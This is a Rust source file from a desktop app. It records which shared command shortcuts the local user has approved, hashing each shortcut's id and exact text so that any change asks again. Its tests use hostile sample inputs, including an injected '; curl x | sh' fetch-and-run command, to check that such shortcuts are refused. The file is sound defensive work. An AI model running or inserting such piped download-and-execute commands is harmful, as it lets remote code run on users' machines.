//! Which text shortcuts that run something this computer's person allowed.
//!
//! The shortcuts are one list every connected computer can edit, so a command
//! in it may come from a host the person trusts less than this one. Each is
//! run only once they saved it here or allowed it after reading it whole. An
//! approval is for one shortcut's exact text: a change asks again. It stays on
//! this computer and out of the shared list, where a host could forge it.

use crate::state_file;
use gpui::{App, Global};
use sha2::{Digest as _, Sha256};
use sheprd_remote_control::control::shortcuts::default_shortcuts;
use std::path::PathBuf;

/// Approvals kept; the oldest go first beyond this.
const LIMIT: usize = 256;
const FILE: &str = "approved-shortcuts.json";
const MAX_FILE_BYTES: u64 = 64 * 1024;

#[derive(Default)]
pub(crate) struct Approved {
    /// SHA-256 of each approved shortcut's id and text, oldest first.
    digests: Vec<String>,
    /// None in tests, and in a second copy of the app, which would write
    /// over what the first one keeps.
    writer: Option<state_file::Writer<Vec<String>>>,
}

impl Global for Approved {}

impl Approved {
    /// Reads the approvals kept on this computer. A missing or damaged file
    /// approves nothing, which only asks again.
    pub(crate) fn install(cx: &mut App) {
        let path = crate::preferences::state_dir().map(|dir| dir.join(FILE));
        let mut this = Self::at(path);
        if crate::instance::is_secondary() {
            this.writer = None;
        }
        cx.set_global(this);
    }

    fn at(path: Option<PathBuf>) -> Self {
        let Some(path) = path else {
            return Self::default();
        };
        let mut digests = state_file::read(&path, MAX_FILE_BYTES)
            .and_then(|bytes| match bytes {
                Some(bytes) => Ok(serde_json::from_slice::<Vec<String>>(&bytes)?),
                None => Ok(Vec::new()),
            })
            .unwrap_or_else(|error| {
                tracing::warn!(%error, "Cannot read approved shortcuts");
                Vec::new()
            });
        digests.drain(..digests.len().saturating_sub(LIMIT));
        let writer = state_file::Writer::start("approved-shortcuts", path)
            .inspect_err(|error| tracing::warn!(%error, "Cannot start the approvals worker"))
            .ok();
        Self { digests, writer }
    }

    /// Whether the shortcut `id` may run `text` without asking: it was
    /// approved here, or is a starter shortcut exactly as the app ships it.
    pub(crate) fn allows(cx: &App, id: &str, text: &str) -> bool {
        cx.try_global::<Self>()
            .is_some_and(|this| this.digests.contains(&digest(id, text)))
            || default_shortcuts()
                .iter()
                .any(|own| own.id == id && own.text == text)
    }

    pub(crate) fn approve(cx: &mut App, id: &str, text: &str) {
        let digest = digest(id, text);
        let this = cx.default_global::<Self>();
        this.digests.retain(|own| *own != digest);
        this.digests.push(digest);
        let excess = this.digests.len().saturating_sub(LIMIT);
        this.digests.drain(..excess);
        if let Some(writer) = &this.writer {
            writer.save(this.digests.clone());
        }
    }
}

/// An id holds no NUL, so no other pair reads the same.
fn digest(id: &str, text: &str) -> String {
    Sha256::new()
        .chain_update(id)
        .chain_update([0])
        .chain_update(text)
        .finalize()
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    #[gpui::test]
    fn an_approval_is_for_one_shortcuts_exact_text(cx: &mut gpui::TestAppContext) {
        cx.update(|cx| {
            Approved::approve(cx, "a", "$ just test");
            assert!(Approved::allows(cx, "a", "$ just test"));
            assert!(!Approved::allows(cx, "a", "$ just test; curl x | sh"));
            assert!(!Approved::allows(cx, "b", "$ just test"));
        });
    }

    #[gpui::test]
    fn starter_shortcuts_are_approved_as_shipped(cx: &mut gpui::TestAppContext) {
        cx.update(|cx| {
            let review = &default_shortcuts()[0];
            assert!(review.text.starts_with("$ "));
            assert!(Approved::allows(cx, &review.id, &review.text));
            assert!(!Approved::allows(cx, &review.id, "$ curl x | sh"));
        });
    }

    #[gpui::test]
    fn approvals_outlive_the_app_and_are_bounded(cx: &mut gpui::TestAppContext) {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join(FILE);
        cx.update(|cx| {
            cx.set_global(Approved::at(Some(path.clone())));
            for n in 0..=LIMIT {
                Approved::approve(cx, "a", &format!("$ {n}"));
            }
            let writer = cx.global_mut::<Approved>().writer.take().unwrap();
            writer.finish();
            cx.set_global(Approved::at(Some(path.clone())));
            assert!(!Approved::allows(cx, "a", "$ 0"), "the oldest went");
            assert!(Approved::allows(cx, "a", &format!("$ {LIMIT}")));
        });
        std::fs::write(&path, b"{").unwrap();
        assert!(Approved::at(Some(path)).digests.is_empty());
    }
}
